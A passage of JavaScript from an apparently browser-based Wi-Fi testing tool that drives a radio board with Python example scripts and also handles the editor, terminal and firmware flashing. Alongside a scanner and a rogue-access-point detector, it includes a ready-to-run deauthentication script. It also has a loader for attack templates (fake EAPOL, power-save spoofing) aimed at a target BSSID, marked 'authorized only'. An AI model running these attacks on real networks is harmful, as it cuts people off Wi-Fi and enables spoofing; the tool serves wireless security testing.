        elif ty == 0 and st == 4:                             # probe request = a client looking around
            c = clients.setdefault(p['addr2'], {"bssid": set(), "probes": set()})
            if p.get('ssid'): c['probes'].add(p['ssid'])
        elif ty == 2:                                         # data = a client talking to an AP
            bss = p.get('addr3')
            for a in (p.get('addr1'), p.get('addr2')):
                if uni(a) and a != bss:                       # skip broadcast/multicast pseudo-clients
                    clients.setdefault(a, {"bssid": set(), "probes": set()})
                    if uni(bss): clients[a]['bssid'].add(bss)
print("")
print(f"=== APs ({len(aps)}) ===")
for b, s in sorted(aps.items()):
    print(f"  {b}  [{motoko.vendor(b)}]  {s}")
print("")
print(f"=== Clients ({len(clients)}) ===")
for mac, c in sorted(clients.items()):
    if c['bssid']:
        for b in c['bssid']:
            ssid = aps.get(b) or '(SSID not heard)'
            print(f"  {mac} [{motoko.vendor(mac)}]  CONNECTED to '{ssid}'  (AP {b} [{motoko.vendor(b)}])")
    else:
        pr = ', '.join(sorted(c['probes'])[:3]) or '(broadcast probe)'
        print(f"  {mac} [{motoko.vendor(mac)}]  PROBING for {pr}")
`,
  "Org network watch": `# Alert whenever an AP answers for one of YOUR org's SSIDs — real or rogue/evil-twin.
# Actively probes for each name + passively catches beacons/probe-responses.
from device import dev
import motoko
ORG_SSIDS = ["MOTOKO-LAB", "CoffeeShop", "Acme-Corp", "Acme-Guest"]   # <- your org's Wi-Fi names
CHANNELS  = [1, 6, 11]
DWELL_MS  = 1500                                                      # per channel
SRC       = "02:00:de:ad:be:02"                                       # MAC our probes come from
want = set(ORG_SSIDS)
dev.connect(); dev.handshake()                                        # reset first for clean RX
dev.filter(0x01 | 0x04)                                               # mgmt (beacons/probe-resp) + data
print(f"Watching for {len(ORG_SSIDS)} org SSIDs across {CHANNELS}. Stop to end.")
seen = set()
while True:
    for ch in CHANNELS:
        dev.set_channel(ch)
        for s in ORG_SSIDS:
            dev.inject(motoko.probe_req(s, SRC))                     # flush hidden/quiet APs
        for fr in dev.recv(DWELL_MS):
            p = motoko.parse(fr['hex'])
            if p.get('subtype') in (5, 8) and p.get('ssid') in want:  # probe-resp or beacon for an org SSID
                b = p['addr3']; key = (b, p['ssid'])
                if key not in seen:
                    seen.add(key)
                    print(f"[RESPONDER] '{p['ssid']}' <- {b} [{motoko.vendor(b)}] ch{fr['channel']} ({fr['rssi']} dBm)")
`,
  "QR generator + probe watch": `# Make a Wi-Fi QR (with the hidden-network flag), print it, then watch for probes to that SSID.
# QR is rendered offline by dev.qr() — no micropip, no internet.
from device import dev
import motoko
SSID = "FreeAirportWiFi"; PASSWORD = "hunter2"; SEC = "WPA"; HIDDEN = True
s = motoko.wifi_qr_string(SSID, PASSWORD, SEC, HIDDEN)
print("Wi-Fi string:", s)
print(dev.qr(s))                         # scannable ASCII QR (offline)
dev.connect(); dev.handshake()           # reset first for clean RX
dev.set_channel(6)
print(f"Watching for anyone probing '{SSID}' on ch6. Stop to end.")
seen = set()
while True:
    for fr in dev.recv(700):
        p = motoko.parse(fr['hex'])
        if p.get('ssid') == SSID and p.get('addr2') not in seen:
            seen.add(p['addr2']); print(f"[SEEN] {p['addr2']} looking for '{SSID}' ({fr['rssi']} dBm)")
`,
  "Deauth (authorized)": `# Authorized RF only. Knocks a client off its AP.
from device import dev
import motoko
dev.connect(); dev.handshake()   # reset for clean state
dev.set_channel(6)
AP = "00:c0:ca:8f:d8:7e"      # target BSSID
VICTIM = "ff:ff:ff:ff:ff:ff"  # broadcast, or a specific client MAC
f = motoko.deauth(VICTIM, AP, reason=7)
print("sent", dev.inject_burst(f, count=64, interval=0.02), "deauth frames")
`
};
function populateTemplates() {
  ui.templateSelect.replaceChildren();
  const add = (label, group) => { const o = document.createElement("option"); o.value = label; o.textContent = group ? `  ${label}` : label; ui.templateSelect.append(o); };
  for (const k of Object.keys(EXAMPLES)) add(k, false);
  let names = [];
  try { names = pyodide.runPython("import motoko, json; json.dumps(motoko.templates())"); names = JSON.parse(names); } catch {}
  const sep = document.createElement("option"); sep.disabled = true; sep.textContent = "— VanHoef templates —"; ui.templateSelect.append(sep);
  for (const n of names) add(`template:${n}`, true);
}
function loadSelectedTemplate() {
  const v = ui.templateSelect.value;
  if (EXAMPLES[v]) { setCode(EXAMPLES[v]); return; }
  if (v.startsWith("template:")) {
    const name = v.slice("template:".length);
    setCode(`# Run the '${name}' template against a target (AUTHORIZED RF ONLY).
from device import dev
import motoko

dev.connect(); dev.handshake()
target = {"bssid": "00:c0:ca:8f:d8:7e", "ssid": "MOTOKO-LAB", "channel": 6}
victim = {"mac": "ff:ff:ff:ff:ff:ff"}   # for directed templates (fake_eapol/ps_spoof/airsnitch)
hexf = dev.run_template("${name}", target=target, victim=victim, count=60, burst=2)
print("${name} on air:", hexf)
`);
  }
}

// -------------------------------------------------------------------------- UI
function createTerminal(container) {
  const t = new window.Terminal({ convertEol: true, cursorBlink: false, disableStdin: true,
    fontFamily: 'Menlo, "Courier New", monospace', fontSize: 13, scrollback: 6000,
    theme: { background: "#0d1420", foreground: "#e6ecf5", cyan: "#33d6c0", red: "#ff8a8d" } });
  const fit = new window.FitAddon.FitAddon(); t.loadAddon(fit); t.open(container); fit.fit(); t.fitAddon = fit; return t;
}
function fitTerminal() { try { term.fitAddon.fit(); } catch {} editorView?.layout?.(); }

// Draggable splitter: resize columns (wide) or rows (narrow).
function setupSplitter() {
  const sp = el("splitter"), ws = document.querySelector(".workspace");
  if (!sp || !ws) return;
  const wide = () => matchMedia("(min-width:920px)").matches;
  let dragging = false;
  const move = (e) => {
    if (!dragging) return;
    const r = ws.getBoundingClientRect();
    if (wide()) {
      const x = Math.max(200, Math.min(r.width - 200, e.clientX - r.left));
      ws.style.gridTemplateColumns = `${x}px 8px 1fr`;
    } else {
      const y = Math.max(120, Math.min(r.height - 120, e.clientY - r.top));
      ws.style.gridTemplateRows = `${y}px 8px 1fr`;
    }
    fitTerminal();
  };
  sp.addEventListener("pointerdown", (e) => {
    dragging = true; sp.classList.add("dragging"); document.body.classList.add("resizing");
    try { sp.setPointerCapture(e.pointerId); } catch {} e.preventDefault();
  });
  window.addEventListener("pointermove", move);
  window.addEventListener("pointerup", () => {
    if (!dragging) return;
    dragging = false; sp.classList.remove("dragging"); document.body.classList.remove("resizing"); fitTerminal();
  });
}
function writeConsole(text, tone = "normal") {
  const color = tone === "error" ? "\x1b[31m" : tone === "system" ? "\x1b[36m" : "";
  term.write(`${color}${String(text).replace(/\n/g, "\r\n")}${color ? "\x1b[0m" : ""}`);
}
function getCode() { return editorView ? editorView.getValue() : ui.fallbackEditor.value; }
function setCode(code) { if (editorView) editorView.setValue(code); ui.fallbackEditor.value = code; }
function updateUi() {
  ui.banner.hidden = "serial" in navigator || demoMode;
  ui.connect.textContent = connected ? "Disconnect" : "Connect";
  ui.statusPill.textContent = connected ? (demoMode ? "simulated" : "connected") : "disconnected";
  ui.statusPill.classList.toggle("on", connected);
  ui.run.disabled = running || !pyodide; ui.stop.disabled = !running;
  ui.flashButton.disabled = running;   // don't reflash mid-run
}

// One-click flash: reuse the open port (if any), then write the firmware via esptool-js.
async function doFlash() {
  if (demoMode) { writeConsole("Simulated board — plug a real board into this machine and reload without ?demo=1 to flash.\n", "system"); return; }
  const label = ui.fwSelect.options[ui.fwSelect.selectedIndex].text;
  if (!confirm(`Flash "${label}" to the board over USB? This overwrites its firmware. Authorized use only.`)) return;
  // Hand esptool the port we already hold, so it doesn't need a second (gesture-losing) prompt.
  let port = null;
  if (connected) {
    port = serial.port;
    try { await Promise.race([disconnect(), new Promise((r) => setTimeout(r, 2500))]); } catch (_) {}
  }
  ui.flashButton.disabled = true; ui.connect.disabled = true;
  writeConsole(`\n[flash] ${label}${port ? " (reusing connected port)" : ""}\n`, "system");
  try {
    await flashFirmware(ui.fwSelect.value, (m) => writeConsole(m + "\n", "system"), port);
  } finally {
    ui.connect.disabled = false; updateUi();
  }
}
async function loadEditor() {
  try {
    const monaco = await loadMonaco();
    editorView = monaco.editor.create(ui.editor, { value: STARTER_SCRIPT, language: "python", theme: "vs-dark",
      automaticLayout: true, minimap: { enabled: false }, scrollBeyondLastLine: false, fontSize: 14, tabSize: 4 });
    ui.editor.classList.add("is-ready");
  } catch (e) { ui.editor.classList.add("is-fallback"); writeConsole(`[Monaco unavailable, using textarea: ${e.message || e}]\n`, "system"); }
}
function loadMonaco() {
  if (window.monaco?.editor) return Promise.resolve(window.monaco);
  return new Promise((resolve, reject) => {
    const configure = () => {
      window.require.config({ paths: { vs: MONACO_BASE_URL } });
      window.MonacoEnvironment = { getWorkerUrl: () => `data:text/javascript;charset=utf-8,${encodeURIComponent(`
        self.MonacoEnvironment = { baseUrl: "${MONACO_BASE_URL}/" };
        importScripts("${MONACO_BASE_URL}/base/worker/workerMain.js");`)}` };
      window.require(["vs/editor/editor.main"], () => resolve(window.monaco), reject);
    };
    if (window.require) return configure();
    const loader = document.createElement("script"); loader.src = `${MONACO_BASE_URL}/loader.js`;
    loader.onload = configure; loader.onerror = () => reject(new Error("Monaco loader failed")); document.head.append(loader);
  });
}
function sleep(ms) {
  return new Promise((resolve, reject) => {
    const deadline = performance.now() + Math.max(0, Number(ms) || 0);
    const tick = () => { if (stopRequested) return reject(new Error("script stopped"));
      const r = deadline - performance.now(); if (r <= 0) return resolve(); window.setTimeout(tick, Math.min(r, 50)); };
    tick();
  });
}

// -------------------------------------------------------------------------- wiring
ui.gateAffirm.addEventListener("click", () => { ui.gate.hidden = true; ui.gate.style.display = "none"; });
ui.connect.addEventListener("click", () => void (connected ? disconnect() : connect()).catch((e) => writeConsole(`[connect failed: ${e.message || e}]\n`, "error")));
ui.run.addEventListener("click", () => void runPython());
ui.stop.addEventListener("click", stopPython);
ui.loadTemplate.addEventListener("click", loadSelectedTemplate);
ui.flashButton.addEventListener("click", () => void doFlash());
ui.clear.addEventListener("click", () => { term.clear(); rxFrames = []; generatedFiles.clear(); renderGeneratedFiles(); });
ui.rawSerial.addEventListener("change", () => { showDebug = ui.rawSerial.checked; });
window.addEventListener("resize", fitTerminal);
window.addEventListener("beforeunload", () => { if (connected) void serial.disconnect("Page closed"); });

ui.fallbackEditor.value = STARTER_SCRIPT; setCode(STARTER_SCRIPT); updateUi();
setupSplitter();
void loadEditor();
void loadPython().catch((e) => { writeConsole(`[Pyodide failed: ${e.message || e}]\n`, "error"); updateUi(); });
